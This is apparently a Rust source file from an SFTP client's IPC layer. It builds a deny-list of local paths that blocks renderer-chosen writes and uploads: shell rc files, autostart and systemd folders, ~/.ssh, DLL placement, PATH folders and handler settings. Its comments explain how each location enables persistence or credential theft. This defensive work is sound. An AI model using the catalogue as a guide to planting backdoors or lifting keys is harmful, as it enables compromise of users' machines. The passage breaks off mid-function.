//! SFTP IPC commands: directory listing, file ops, download/upload, and the
//! "open with system editor" flow (temp download + watch + auto re-upload).

use std::future::Future;
use std::path::PathBuf;
use std::pin::Pin;
use std::sync::atomic::Ordering;
use std::sync::Arc;

use notify::Watcher;
use tauri::{AppHandle, Manager};
use tokio::io::AsyncWriteExt;

use std::sync::Arc as StdArc;

use crate::sftp::{
    edit_temp_dir, staged_file_name, EditRegistry, EditWatch, SftpRegistry, STAGE_FILE_MAX_AGE,
};
use crate::ssh_client::SessionRegistry;
use crate::AppState;

use super::{CmdError, CmdResult};
use directories::ProjectDirs;

/// What a renderer-supplied local path is about to be used for (A6-02). The
/// rules differ because the danger does: a WRITE can plant code or a login
/// backdoor, a READ can lift credentials out to a server, and merely
/// revealing a folder in the file manager does neither.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LocalAccess {
    /// Create, replace, rename or delete. Also refuses the places where a
    /// write becomes code execution or a persistent backdoor.
    Write,
    /// Read a file's contents to upload them. Also refuses SSHSpan's own
    /// configuration directory and EVERYTHING under `~/.ssh` except public
    /// keys (`*.pub`): the private keys, but equally `config`, `known_hosts`
    /// and `authorized_keys` - uploading one of those means copying it out of
    /// `~/.ssh` first. (The rule is deliberately by directory, not by guessing
    /// which file names are secret: a private key can be called anything.)
    Read,
    /// Only the base rules (app data, system directories): for revealing a
    /// location in the file manager.
    Basic,
    /// A write to a path a human picked in the native save dialog: the same
    /// rules as [`Self::Write`]. A pick used to skip most of the deny-list,
    /// since a human chose the place - but the renderer or the server
    /// suggests the name, and one Save (plus "Replace?", or nothing for a
    /// file that is not there yet) put a DLL in the install folder, a
    /// `.bashrc` or a `.gitconfig` in home. A dotfile can be saved elsewhere
    /// and moved. Kept as a kind of its own so a caller says where the path
    /// came from.
    DialogWrite,
}

/// Shell startup and logout files in the home folder: anything planted there
/// runs the next time a shell starts or ends (bash, zsh, sh, ksh, csh/tcsh)
/// or a graphical session begins (the X session scripts). `.inputrc` too: a
/// readline key binding can type a whole command line into every bash.
const SHELL_STARTUP_FILES: [&str; 24] = [
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".bash_logout",
    ".bash_aliases",
    ".profile",
    ".inputrc",
    ".zshrc",
    ".zprofile",
    ".zshenv",
    ".zlogin",
    ".zlogout",
    ".kshrc",
    ".mkshrc",
    ".cshrc",
    ".tcshrc",
    ".login",
    ".logout",
    ".xprofile",
    ".xinitrc",
    ".xserverrc",
    ".xsession",
    ".xsessionrc",
    ".Xsession",
];

/// Folders in the home folder that shells read startup code from.
const HOME_SHELL_DIRS: [&str; 1] = [".profile.d"];

/// Folders in the XDG config folder that shells read startup code from:
/// fish, PowerShell (on Linux and macOS) and nushell.
const CONFIG_SHELL_DIRS: [&str; 3] = ["fish", "powershell", "nushell"];

/// Folders in the XDG config folder whose contents run at login: XDG
/// autostart entries, KDE's login and logout scripts, systemd user units, and
/// the environment systemd gives every user service.
const CONFIG_STARTUP_DIRS: [&str; 6] = [
    "autostart",
    "autostart-scripts",
    "plasma-workspace/env",
    "plasma-workspace/shutdown",
    "systemd/user",
    "environment.d",
];

/// Files and folders in the home folder whose contents run when a program is
/// next used: git's settings (core.sshCommand, hooks and fsmonitor run
/// commands), the PAM environment (read at every login) and the editors'
/// startup files - SSHSpan's own edit flow starts the system editor.
const HOME_PROGRAM_FILES: [&str; 12] = [
    ".gitconfig",
    ".pam_environment",
    ".vimrc",
    ".gvimrc",
    ".exrc",
    ".vim",
    "_vimrc",
    "_gvimrc",
    "vimfiles",
    ".emacs",
    ".emacs.el",
    ".emacs.d",
];

/// The same for git, Neovim and Emacs in the XDG config folder.
const CONFIG_PROGRAM_DIRS: [&str; 3] = ["git", "nvim", "emacs"];

/// The XDG user-dirs settings in the XDG config folder. They name the
/// Downloads folder - where SSHSpan's save dialogs open, read again for each
/// dialog - and the other user folders: a download over them pointed the
/// next save dialog at a folder of settings, with the name of a settings file
/// already filled in.
const CONFIG_FOLDER_SETTINGS: [&str; 2] = ["user-dirs.dirs", "user-dirs.locale"];

/// The folder settings in the XDG config folders `config`
/// ([`CONFIG_FOLDER_SETTINGS`]). Pure so the layout can be unit-tested
/// anywhere.
fn folder_settings_locations(config: &[PathBuf]) -> Vec<PathBuf> {
    config
        .iter()
        .flat_map(|c| CONFIG_FOLDER_SETTINGS.iter().map(move |name| c.join(name)))
        .collect()
}

/// Where the desktop's opener (xdg-open, gio, kde-open) looks up which
/// program handles a file type or a URL scheme: the desktop entries in the XDG
/// data folders (`applications`: also `mimeapps.list`, `defaults.list`,
/// `mimeinfo.cache` and SSHSpan's own `sshspan://` handler entry) and the
/// `mimeapps.list` files in the XDG config folders. A file written there
/// decides what SSHSpan's own opener calls start.
const DATA_HANDLER_DIRS: [&str; 1] = ["applications"];

/// The handler-association locations in the XDG config folders `config` and
/// data folders `data` ([`DATA_HANDLER_DIRS`]). Pure so the layout can be
/// unit-tested anywhere.
fn handler_settings_locations(config: &[PathBuf], data: &[PathBuf]) -> Vec<PathBuf> {
    config
        .iter()
        .map(|c| c.join("mimeapps.list"))
        .chain(
            data.iter()
                .flat_map(|d| DATA_HANDLER_DIRS.iter().map(move |rel| join_parts(d, rel))),
        )
        .collect()
}

/// The user's own command folders, which are (or are typically) on the PATH:
/// a program planted there runs in place of the one the user meant.
const HOME_PATH_DIRS: [&str; 2] = [".local/bin", "bin"];

/// The program locations of the home folder `home`: its command folders and
/// every folder of the PATH (`path`) inside it - but not the home folder
/// itself, which would refuse every download into it - git's settings, the
/// PAM environment and the editors' startup files, also in the XDG config
/// folders `config`. Pure so the layout can be unit-tested anywhere.
fn home_program_locations(
    home: &std::path::Path,
    config: &[PathBuf],
    path: &[PathBuf],
) -> Vec<PathBuf> {
    let on_path = path.iter().filter(|dir| {
        dir.is_absolute()
            && super::path_starts_with(dir, home)
            && !super::path_starts_with(home, dir)
    });
    let locations = HOME_PATH_DIRS
        .iter()
        .map(|rel| join_parts(home, rel))
        .chain(on_path.cloned())
        .chain(HOME_PROGRAM_FILES.iter().map(|name| home.join(name)))
        .chain(
            config
                .iter()
                .flat_map(|c| CONFIG_PROGRAM_DIRS.iter().map(move |dir| c.join(dir))),
        );
    distinct(locations.map(Some))
}

/// The program locations on Windows: the WindowsApps folder (on the PATH),
/// Office's startup folders and Normal template, Windows Terminal's settings
/// (in each of its package folders, `terminal_packages`, and for the
/// unpackaged install with its fragments) and Neovim's config folder.
/// `appdata` and `local_appdata` are `%APPDATA%` and `%LOCALAPPDATA%`. Pure
/// so the layout can be unit-tested anywhere.
fn windows_program_locations(
    appdata: Option<&std::path::Path>,
    local_appdata: Option<&std::path::Path>,
    terminal_packages: &[PathBuf],
) -> Vec<PathBuf> {
    let roaming = appdata.into_iter().flat_map(|base| {
        [
            "Microsoft/Word/STARTUP",
            "Microsoft/Excel/XLSTART",
            "Microsoft/Templates/Normal.dotm",
        ]
        .map(|rel| join_parts(base, rel))
    });
    let local = local_appdata.into_iter().flat_map(|base| {
        [
            "Microsoft/WindowsApps",
            "Microsoft/Windows Terminal/settings.json",
            "Microsoft/Windows Terminal/Fragments",
            "nvim",
        ]
        .map(|rel| join_parts(base, rel))
    });
    let terminal = terminal_packages
        .iter()
        .map(|package| join_parts(package, "LocalState/settings.json"));
    roaming.chain(local).chain(terminal).collect()
}

/// Windows Terminal's package folders in `packages` (`%LOCALAPPDATA%\Packages`):
/// the stable, preview and canary installs.
fn windows_terminal_packages(packages: &std::path::Path) -> Vec<PathBuf> {
    std::fs::read_dir(packages)
        .into_iter()
        .flatten()
        .flatten()
        .filter(|entry| {
            entry
                .file_name()
                .to_string_lossy()
                .to_ascii_lowercase()
                .starts_with("microsoft.windowsterminal")
        })
        .map(|entry| entry.path())
        .collect()
}

/// `base` joined with a `/`-separated relative path, one component at a time.
fn join_parts(base: &std::path::Path, rel: &str) -> PathBuf {
    rel.split('/')
        .fold(base.to_path_buf(), |dir, part| dir.join(part))
}

/// The per-user (`appdata`) and all-users (`program_data`) Windows Startup
/// folders. Pure so the Windows layout can be unit-tested anywhere.
fn windows_startup_dirs(
    appdata: Option<&std::path::Path>,
    program_data: Option<&std::path::Path>,
) -> Vec<PathBuf> {
    [appdata, program_data]
        .into_iter()
        .flatten()
        .map(|base| join_parts(base, "Microsoft/Windows/Start Menu/Programs/Startup"))
        .collect()
}

/// The PowerShell profile folders on Windows (`PowerShell` for PowerShell 7,
/// `WindowsPowerShell` for 5.1): in the Documents folder where Windows says
/// it is (OneDrive may have moved it) and in `~/Documents`. Pure so the
/// layout can be unit-tested anywhere.
fn powershell_profile_dirs(
    documents: Option<&std::path::Path>,
    home: Option<&std::path::Path>,
) -> Vec<PathBuf> {
    distinct([
        documents.map(std::path::Path::to_path_buf),
        home.map(|h| h.join("Documents")),
    ])
    .iter()
    .flat_map(|root| ["PowerShell", "WindowsPowerShell"].map(|name| root.join(name)))
    .collect()
}

/// The login and shell startup locations of the home folder `home`, with
/// `config` and `data` the XDG config and data folders (`~/.config` and
/// `~/.local/share`, plus wherever `XDG_CONFIG_HOME` / `XDG_DATA_HOME` move
/// them). Returns (startup folders, shell startup files and folders). Pure so
/// the layout can be unit-tested anywhere.
fn home_startup_locations(
    home: &std::path::Path,
    config: &[PathBuf],
    data: &[PathBuf],
) -> (Vec<PathBuf>, Vec<PathBuf>) {
    let startup = config
        .iter()
        .flat_map(|c| {
            CONFIG_STARTUP_DIRS
                .iter()
                .map(move |rel| join_parts(c, rel))
        })
        .chain(data.iter().map(|d| join_parts(d, "systemd/user")))
        .chain([join_parts(home, "Library/LaunchAgents")])
        .collect();
    let shell = SHELL_STARTUP_FILES
        .iter()
        .chain(HOME_SHELL_DIRS.iter())
        .map(|name| home.join(name))
        .chain(
            config
                .iter()
                .flat_map(|c| CONFIG_SHELL_DIRS.iter().map(move |dir| c.join(dir))),
        )
        .collect();
    (startup, shell)
}

/// The bundle identifier in `tauri.conf.json`. The webview keeps its profile
/// (storage, cache) in per-user folders named after it - on Windows the
/// WebView2 user-data folder is `%LOCALAPPDATA%\<identifier>`.
const BUNDLE_IDENTIFIER: &str = "org.sshspan.app";

/// Where SSHSpan's program lives ([`app_program_locations`]).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
struct AppProgram {
    /// The install folder (or the executable alone), the `.app` bundle, the
    /// AppImage.
    files: Vec<PathBuf>,
    /// Folders where a DLL beside the executable is protected: the
    /// executable's own folder, when only the executable itself is.
    dll_dirs: Vec<PathBuf>,
}

/// Where SSHSpan's program lives, from the running executable `exe` and the
/// AppImage it was started from (`appimage`, `$APPIMAGE`): the folder the
/// executable is in - the install folder, where a planted DLL or a replaced
/// executable runs at the next start - or, on macOS, the whole `.app`
/// bundle; the AppImage file itself. When the executable runs straight from
/// the home folder `home`, a folder above it, a drive root, or one of the
/// user's own folders (`personal`: Downloads, the Desktop, Documents, where
/// a portable copy is often run from), only the executable is protected,
/// and on Windows (`windows`) the DLLs beside it, which it would load at its
/// next start: the whole folder would refuse every ordinary download into
/// it. A relative path is ignored. Pure so the layout can be unit-tested
/// anywhere.
fn app_program_locations(
    exe: Option<&std::path::Path>,
    appimage: Option<&std::path::Path>,
    home: Option<&std::path::Path>,
    personal: &[PathBuf],
    windows: bool,
) -> AppProgram {
    let mut dll_dirs = Vec::new();
    let program = exe.filter(|e| e.is_absolute()).map(|exe| {
        let Some(dir) = exe.parent() else {
            return exe.to_path_buf();
        };
        let named = |p: &std::path::Path, name: &str| {
            p.file_name()
                .is_some_and(|n| n.to_string_lossy().eq_ignore_ascii_case(name))
        };
        // <bundle>.app/Contents/MacOS/<exe>
        if let Some(bundle) = dir
            .parent()
            .filter(|contents| named(dir, "MacOS") && named(contents, "Contents"))
            .and_then(std::path::Path::parent)
            .filter(|b| {
                b.extension()
                    .is_some_and(|ext| ext.eq_ignore_ascii_case("app"))
            })
        {
            return bundle.to_path_buf();
        }
        // The folder is too wide to protect when it is a drive root, the
        // home folder or above it, or one of the user's own folders (or
        // above one).
        let too_wide = dir.parent().is_none()
            || home.is_some_and(|home| super::path_starts_with(home, dir))
            || personal.iter().any(|p| super::path_starts_with(p, dir));
        if too_wide {
            if windows {
                dll_dirs.push(dir.to_path_buf());
            }
            exe.to_path_buf()
        } else {
            dir.to_path_buf()
        }
    });
    let appimage = appimage
        .filter(|a| a.is_absolute())
        .map(std::path::Path::to_path_buf);
    AppProgram {
        files: distinct([program, appimage]),
        dll_dirs,
    }
}

/// SSHSpan's local data and cache folders beyond the vault's: its own
/// (`own`: the local data and cache folders of its project directories) and
/// the per-user folders named after [`BUNDLE_IDENTIFIER`] under each of
/// `bases` (the data, local data, cache and config folders) - the webview's
/// profile among them - plus, under `home`, the folder macOS keeps the
/// webview's data in. Pure so the layout can be unit-tested anywhere.
fn app_data_locations(
    own: &[PathBuf],
    bases: &[PathBuf],
    home: Option<&std::path::Path>,
) -> Vec<PathBuf> {
    let named = bases.iter().map(|base| base.join(BUNDLE_IDENTIFIER));
    let webkit = home.map(|h| join_parts(h, "Library/WebKit").join(BUNDLE_IDENTIFIER));
    distinct(own.iter().cloned().chain(named).chain(webkit).map(Some))
}

/// The paths given, without the missing ones and without repeats.
fn distinct(paths: impl IntoIterator<Item = Option<PathBuf>>) -> Vec<PathBuf> {
    let mut out: Vec<PathBuf> = Vec::new();
    for path in paths.into_iter().flatten() {
        if !out.contains(&path) {
            out.push(path);
        }
    }
    out
}

/// The locations [`SensitiveLocations`] protects, as plain paths - before
/// they are resolved.
#[derive(Debug, Clone, Default)]
struct Locations {
    /// SSHSpan's data directory (the vault).
    app_data_dir: Option<PathBuf>,
    /// SSHSpan's managed config directory. It is a SIBLING of the app data
    /// directory, so the app-data rule does not cover it, and it holds the
    /// managed ssh config whose arbitrary-write command was de-registered
    /// because a `ProxyCommand` there runs on the next `ssh`.
    managed_config_dir: Option<PathBuf>,
    /// The user's `~/.ssh`: `config` (ProxyCommand), `authorized_keys`, keys.
    ssh_dir: Option<PathBuf>,
    /// Folders whose contents run at login: the Windows Startup folders, XDG
    /// autostart, systemd user units, launchd agents, ...
    startup_dirs: Vec<PathBuf>,
    /// Shell startup files, and the folders shells read startup code from
    /// (fish, PowerShell, nushell, `~/.profile.d`).
    shell_startup: Vec<PathBuf>,
    /// What runs when a program is next used: the user's folders on the PATH,
    /// git's settings, the editors' startup files, Office's startup folders,
    /// Windows Terminal's settings, ...
    program_files: Vec<PathBuf>,
    /// The XDG user-dirs settings ([`folder_settings_locations`]).
    folder_settings: Vec<PathBuf>,
    /// Where the desktop looks up the program for a file type or URL scheme
    /// ([`handler_settings_locations`]).
    handler_settings: Vec<PathBuf>,
    /// The XDG config folders, where `<desktop>-mimeapps.list` is read too.
    config_dirs: Vec<PathBuf>,
    /// SSHSpan's program: the install folder (or the executable), the `.app`
    /// bundle, the running AppImage ([`app_program_locations`]).
    app_program: Vec<PathBuf>,
    /// Folders where a DLL beside the executable is SSHSpan's program too.
    app_program_dll_dirs: Vec<PathBuf>,
    /// SSHSpan's data beyond the vault: the local data and cache folders and
    /// the webview's profile ([`app_data_locations`]).
    app_data: Vec<PathBuf>,
    /// The system folders (see [`super::system_dirs`]).
    system_dirs: Vec<PathBuf>,
}

impl Locations {
    /// This machine's locations.
    fn current() -> Self {
        let home = dirs::home_dir();
        let project = ProjectDirs::from("org", "sshspan", "SSHSpan");
        let env_dir = |var: &str| {
            std::env::var_os(var)
                .map(PathBuf::from)
                .filter(|p| p.is_absolute())
        };
        let path: Vec<PathBuf> = std::env::var_os("PATH")
            .map(|p| std::env::split_paths(&p).collect())
            .unwrap_or_default();
        let (
            mut startup_dirs,
            mut shell_startup,
            mut program_files,
            folder_settings,
            handler_settings,
            config_dirs,
        ) = match &home {
            Some(home) => {
                let config = distinct([Some(home.join(".config")), env_dir("XDG_CONFIG_HOME")]);
                let data = distinct([
                    Some(join_parts(home, ".local/share")),
                    env_dir("XDG_DATA_HOME"),
                ]);
                let (startup, shell) = home_startup_locations(home, &config, &data);
                (
                    startup,
                    shell,
                    home_program_locations(home, &config, &path),
                    folder_settings_locations(&config),
                    handler_settings_locations(&config, &data),
                    config,
                )
            }
            None => Default::default(),
        };
        if cfg!(windows) {
            startup_dirs.extend(windows_startup_dirs(
                dirs::config_dir().as_deref(),
                env_dir("ProgramData").as_deref(),
            ));
            shell_startup.extend(powershell_profile_dirs(
                dirs::document_dir().as_deref(),
                home.as_deref(),
            ));
            let local = dirs::data_local_dir();
            let terminal = local
                .as_ref()
                .map(|l| windows_terminal_packages(&l.join("Packages")))
                .unwrap_or_default();
            program_files.extend(windows_program_locations(
                dirs::config_dir().as_deref(),
                local.as_deref(),
                &terminal,
            ));
        }
        let exe = std::env::current_exe().ok();
        let personal: Vec<PathBuf> = [
            dirs::download_dir(),
            dirs::desktop_dir(),
            dirs::document_dir(),
        ]
        .into_iter()
        .flatten()
        .collect();
        let program = app_program_locations(
            exe.as_deref(),
            env_dir("APPIMAGE").as_deref(),
            home.as_deref(),
            &personal,
            cfg!(windows),
        );
        let own: Vec<PathBuf> = project
            .iter()
            .flat_map(|d| {
                [
                    d.data_local_dir().to_path_buf(),
                    d.cache_dir().to_path_buf(),
                ]
            })
            .collect();
        let bases: Vec<PathBuf> = [
            dirs::data_dir(),
            dirs::data_local_dir(),
            dirs::cache_dir(),
            dirs::config_dir(),
        ]
        .into_iter()
        .flatten()
        .collect();
        Self {
            app_data_dir: project.as_ref().map(|d| d.data_dir().to_path_buf()),
            managed_config_dir: project.as_ref().map(|d| d.config_dir().to_path_buf()),
            ssh_dir: home.as_ref().map(|h| h.join(".ssh")),
            startup_dirs,
            shell_startup,
            program_files,
            folder_settings,
            handler_settings,
            config_dirs,
            app_program: program.files,
            app_program_dll_dirs: program.dll_dirs,
            app_data: app_data_locations(&own, &bases, home.as_deref()),
            system_dirs: super::system_dirs(),
        }
    }

    /// Resolve every location, once (see [`Protected`]).
    fn resolve(self) -> SensitiveLocations {
        let all = |paths: Vec<PathBuf>| -> Vec<Protected> {
            paths.into_iter().map(Protected::new).collect()
        };
        SensitiveLocations {
            app_data_dir: self.app_data_dir.map(Protected::new),
            managed_config_dir: self.managed_config_dir.map(Protected::new),
            ssh_dir: self.ssh_dir.map(Protected::new),
            startup_dirs: all(self.startup_dirs),
            shell_startup: all(self.shell_startup),
            program_files: all(self.program_files),
            folder_settings: all(self.folder_settings),
            handler_settings: all(self.handler_settings),
            config_dirs: all(self.config_dirs),
            app_program: all(self.app_program),
            app_program_dll_dirs: all(self.app_program_dll_dirs),
            app_data: all(self.app_data),
            system_dirs: all(self.system_dirs),
        }
    }
}

/// One protected location in each spelling a path can reach it by: as
/// configured, and resolved through whatever part of it exists (`~/.ssh` is
/// often a link into a dotfiles checkout; a Startup folder that does not
/// exist yet still resolves through the folders above it). Resolved ONCE,
/// when the [`SensitiveLocations`] are built: a check after that is a
/// comparison, without touching the disk. (Every location used to be
/// resolved again for every file of a folder transfer - about 50 resolutions
/// per file: 4 s for 10,000 files on Linux, about 90 s on Windows, before
/// anything was queued.)
#[derive(Debug, Clone)]
struct Protected {
    spellings: Vec<PathBuf>,
}

impl Protected {
    fn new(location: PathBuf) -> Self {
        let resolved = resolved_local_path(&location);
        let mut spellings = vec![location];
        if resolved != spellings[0] {
            spellings.push(resolved);
        }
        Self { spellings }
    }

    /// `path` is this location or inside it.
    fn covers(&self, path: &std::path::Path) -> bool {
        self.spellings
            .iter()
            .any(|s| super::path_starts_with(path, s))
    }

    /// This location is `path` or inside it: deleting or moving `path` takes
    /// the location along.
    fn is_within(&self, path: &std::path::Path) -> bool {
        self.spellings
            .iter()
            .any(|s| super::path_starts_with(s, path))
    }

    /// `path` is this location itself.
    fn is(&self, path: &std::path::Path) -> bool {
        self.spellings
            .iter()
            .any(|s| super::path_starts_with(path, s) && super::path_starts_with(s, path))
    }
}

const VAULT_REFUSAL: &str = "The application data directory is off-limits for SFTP transfers.";
const SYSTEM_REFUSAL: &str = "System directories are off-limits for SFTP transfers.";
const MANAGED_CONFIG_REFUSAL: &str =
    "SSHSpan's own configuration folder is off-limits for SFTP transfers.";

/// How long [`SensitiveLocations::current`] reuses one resolution of the
/// locations: short, so a `~/.ssh` re-linked elsewhere is recognised within
/// seconds; long enough that a queue starting thousands of downloads
/// resolves them a handful of times, not once per job (+9 ms per job on
/// Windows).
const SENSITIVE_REUSE: std::time::Duration = std::time::Duration::from_secs(5);

/// Local locations a (possibly compromised) renderer must not be able to aim a
/// transfer or a local-pane mutation at, resolved (see [`Protected`]). The
/// renderer supplies these paths as plain strings; this is a deny-list, not a
/// dialog-bound grant, and says so in its limits: anything outside it is
/// still reachable (see the A6-02 notes on `sftp_download`). A path picked in
/// the native save dialog is judged against the same list
/// ([`Self::write_hit`]): a dialog-picked download, and a text export
/// (`super::system_write_text_file`).
pub(crate) struct SensitiveLocations {
    /// SSHSpan's data directory (the vault): refused for every access (the
    /// base rules), and listed so that deleting or moving a folder that
    /// CONTAINS it is refused too.
    app_data_dir: Option<Protected>,
    managed_config_dir: Option<Protected>,
    ssh_dir: Option<Protected>,
    startup_dirs: Vec<Protected>,
    shell_startup: Vec<Protected>,
    program_files: Vec<Protected>,
    folder_settings: Vec<Protected>,
    /// The handler associations ([`handler_settings_locations`]).
    handler_settings: Vec<Protected>,
    /// The XDG config folders: `<desktop>-mimeapps.list` directly in one.
    config_dirs: Vec<Protected>,
    /// SSHSpan's program: refused for writes and deletes - a dialog-approved
    /// write included; reading stays allowed.
    app_program: Vec<Protected>,
    /// Folders in which a `.dll` is SSHSpan's program too.
    app_program_dll_dirs: Vec<Protected>,
    /// SSHSpan's data and caches: refused for writes and deletes; reading
    /// stays allowed.
    app_data: Vec<Protected>,
    /// Refused for every access (the base rules).
    system_dirs: Vec<Protected>,
}

impl SensitiveLocations {
    /// This machine's locations, resolved - reused for [`SENSITIVE_REUSE`].
    pub(crate) fn current() -> Arc<Self> {
        type Cached = Option<(std::time::Instant, Arc<SensitiveLocations>)>;
        static LAST: std::sync::Mutex<Cached> = std::sync::Mutex::new(None);
        let mut last = LAST
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if let Some((at, locations)) = last.as_ref() {
            if at.elapsed() < SENSITIVE_REUSE {
                return Arc::clone(locations);
            }
        }
        let fresh = Arc::new(Locations::current().resolve());
        *last = Some((std::time::Instant::now(), Arc::clone(&fresh)));
        fresh
    }

    /// The rules for every access, a dialog-approved path included: nothing
    /// in SSHSpan's data folder (the vault), nothing in a system folder.
    fn base_refusal(&self, path: &std::path::Path) -> Option<&'static str> {
        if self.app_data_dir.as_ref().is_some_and(|d| d.covers(path)) {
            return Some(VAULT_REFUSAL);
        }
        self.system_dirs
            .iter()
            .any(|d| d.covers(path))
            .then_some(SYSTEM_REFUSAL)
    }

    /// Whether `path`, as written or resolved, is in a system folder.
    fn in_system_dir(&self, path: &std::path::Path) -> bool {
        let resolved = resolved_local_path(path);
        self.system_dirs
            .iter()
            .any(|d| d.covers(path) || d.covers(&resolved))
    }

    /// Why `path` is off-limits for `access` by the deny-list, if it is. A
    /// comparison only: pass the path in its literal AND its resolved
    /// spelling (see [`Self::path_refusal`]).
    fn refusal(&self, path: &std::path::Path, access: LocalAccess) -> Option<&'static str> {
        match access {
            LocalAccess::Basic => None,
            // A path picked in the save dialog gets the rule of a typed one:
            // a human picked it, but the renderer or the server suggested
            // its name, and Save (plus "Replace?" - or nothing, for a file
            // that is not there yet) is not a decision to plant what runs.
            LocalAccess::Write | LocalAccess::DialogWrite => {
                self.write_hit(path).map(WriteHit::download_refusal)
            }
            LocalAccess::Read => self.read_refusal(path),
        }
    }

    /// Why `path` may not be uploaded, if so: SSHSpan's data and
    /// configuration folders, and everything in `~/.ssh` but public keys -
    /// they are not secret, and putting one on a server is an everyday SSH
    /// task. Reading a startup or settings file (dotfile syncing) is
    /// ordinary. A comparison only (see [`Self::refusal`]).
    fn read_refusal(&self, path: &std::path::Path) -> Option<&'static str> {
        let covered =
            |location: &Option<Protected>| location.as_ref().is_some_and(|l| l.covers(path));
        if covered(&self.app_data_dir) {
            return Some(VAULT_REFUSAL);
        }
        if covered(&self.managed_config_dir) {
            return Some(MANAGED_CONFIG_REFUSAL);
        }
        // Before the `.pub` allowance below: a file named like a public key
        // is still what SSHSpan wrote if it is one of its exports.
        if is_own_secret_export(path) {
            return Some(OWN_EXPORT_READ_REFUSAL);
        }
        let public_key = path
            .extension()
            .is_some_and(|ext| ext.eq_ignore_ascii_case("pub"));
        (covered(&self.ssh_dir) && !public_key).then_some(SSH_DIR_READ_REFUSAL)
    }

    /// Where a write may never go - the write deny-list, by kind: SSHSpan's
    /// vault, configuration, program and data; `~/.ssh` (nothing is ever
    /// written there by a renderer-chosen path); places whose contents run
    /// at login, when a shell starts or when a program is next used; and the
    /// folder settings that steer where the save dialogs open. One rule for
    /// every write a renderer can aim: a typed path, a path picked in the
    /// save dialog - a download or a text export - and every local path a
    /// remote name leads to. A comparison only (see [`Self::refusal`]).
    fn write_hit(&self, path: &std::path::Path) -> Option<WriteHit> {
        self.write_hit_with(path, false)
    }

    /// [`Self::write_hit`], with `~/.ssh` allowed when `ssh_dir_allowed`:
    /// for the files SSHSpan itself makes, a private-key export or a vault
    /// backup ([`own_export_refusal`]).
    fn write_hit_with(&self, path: &std::path::Path, ssh_dir_allowed: bool) -> Option<WriteHit> {
        let covered =
            |location: &Option<Protected>| location.as_ref().is_some_and(|l| l.covers(path));
        let any = |locations: &[Protected]| locations.iter().any(|l| l.covers(path));
        if covered(&self.app_data_dir) {
            return Some(WriteHit::Vault);
        }
        if covered(&self.managed_config_dir) {
            return Some(WriteHit::ManagedConfig);
        }
        if !ssh_dir_allowed && covered(&self.ssh_dir) {
            return Some(WriteHit::SshDir);
        }
        if any(&self.startup_dirs) {
            return Some(WriteHit::StartupFolder);
        }
        if any(&self.shell_startup) {
            return Some(WriteHit::ShellStartup);
        }
        if any(&self.program_files) {
            return Some(WriteHit::ProgramSettings);
        }
        if any(&self.folder_settings) {
            return Some(WriteHit::FolderSettings);
        }
        if any(&self.handler_settings) || self.is_desktop_mimeapps(path) {
            return Some(WriteHit::HandlerSettings);
        }
        // A DLL beside the executable, a replaced AppImage or a file in the
        // webview's profile loads or runs at SSHSpan's next start.
        if self.holds_program(path) || any(&self.app_data) {
            return Some(WriteHit::AppFiles);
        }
        None
    }

    /// Whether `path` is a `<desktop>-mimeapps.list` directly in an XDG config
    /// folder (`gnome-mimeapps.list`, `kde-mimeapps.list`, ...).
    fn is_desktop_mimeapps(&self, path: &std::path::Path) -> bool {
        path.file_name()
            .and_then(|n| n.to_str())
            .is_some_and(|n| n.to_ascii_lowercase().ends_with("-mimeapps.list"))
            && path
                .parent()
                .is_some_and(|dir| self.config_dirs.iter().any(|c| c.is(dir)))
    }

    /// Whether `path` is SSHSpan's program: in the install folder, the
    /// executable, the AppImage, the `.app` bundle - or a DLL right beside
    /// the executable where only the executable is protected (Windows loads
    /// it at the next start).
    fn holds_program(&self, path: &std::path::Path) -> bool {
        let beside_as_dll = path
            .extension()
            .is_some_and(|ext| ext.eq_ignore_ascii_case("dll"))
            && path
                .parent()
                .is_some_and(|dir| self.app_program_dll_dirs.iter().any(|d| d.is(dir)));
        beside_as_dll || self.app_program.iter().any(|f| f.covers(path))
    }

    /// Why a path - in its literal and its resolved spelling - is off-limits
    /// for `access`: the base rules first, then the deny-list.
    fn path_refusal(
        &self,
        literal: &std::path::Path,
        resolved: &std::path::Path,
        access: LocalAccess,
    ) -> Option<&'static str> {
        let spellings = [resolved, literal];
        spellings
            .iter()
            .find_map(|p| self.base_refusal(p))
            .or_else(|| spellings.iter().find_map(|p| self.refusal(p, access)))
    }

    /// Why nothing in the folder (literal and resolved spelling) may be
    /// uploaded: the base rules and SSHSpan's configuration folder refuse
    /// every file in it. (`~/.ssh` does not: its public keys may be uploaded,
    /// so its files are judged one by one.)
    fn folder_read_refusal(
        &self,
        literal: &std::path::Path,
        resolved: &std::path::Path,
    ) -> Option<&'static str> {
        let spellings = [resolved, literal];
        spellings
            .iter()
            .find_map(|p| self.base_refusal(p))
            .or_else(|| {
                spellings
                    .iter()
                    .any(|p| {
                        self.managed_config_dir
                            .as_ref()
                            .is_some_and(|d| d.covers(p))
                    })
                    .then_some(MANAGED_CONFIG_REFUSAL)
            })
    }

    /// Which protected location `path` HOLDS (is that location, or a folder
    /// above it), if any: deleting or moving such a folder deletes or moves
    /// the protected location with it - the home folder takes `~/.ssh`, the
    /// shell rc files and SSHSpan's data along. Both spellings of `path`
    /// (literal and resolved) are compared with both spellings of each
    /// location (a `~/.ssh` that is a link into a dotfiles checkout makes
    /// the checkout hold the keys).
    fn held_by(&self, path: &std::path::Path) -> Option<&'static str> {
        let resolved = resolved_local_path(path);
        let holds =
            |location: &Protected| location.is_within(path) || location.is_within(&resolved);
        let single: [(&Option<Protected>, &'static str); 3] = [
            (&self.ssh_dir, "your ~/.ssh folder"),
            (&self.managed_config_dir, "SSHSpan's configuration folder"),
            (&self.app_data_dir, "SSHSpan's data folder (the vault)"),
        ];
        if let Some((_, what)) = single
            .iter()
            .find(|(location, _)| location.as_ref().is_some_and(holds))
        {
            return Some(what);
        }
        if self.startup_dirs.iter().any(holds) {
            return Some("a startup folder (what is in it runs at login)");
        }
        if self.shell_startup.iter().any(holds) {
            return Some("a shell startup file (.bashrc, .profile, ...)");
        }
        if self.program_files.iter().any(holds) {
            return Some("a folder on your PATH or a settings file that runs commands");
        }
        if self.folder_settings.iter().any(holds) {
            return Some("your folder settings (user-dirs.dirs)");
        }
        if self.handler_settings.iter().any(holds) {
            return Some("your file-type and link handler settings (mimeapps.list, applications)");
        }
        if self.app_program.iter().any(holds) || self.app_data.iter().any(holds) {
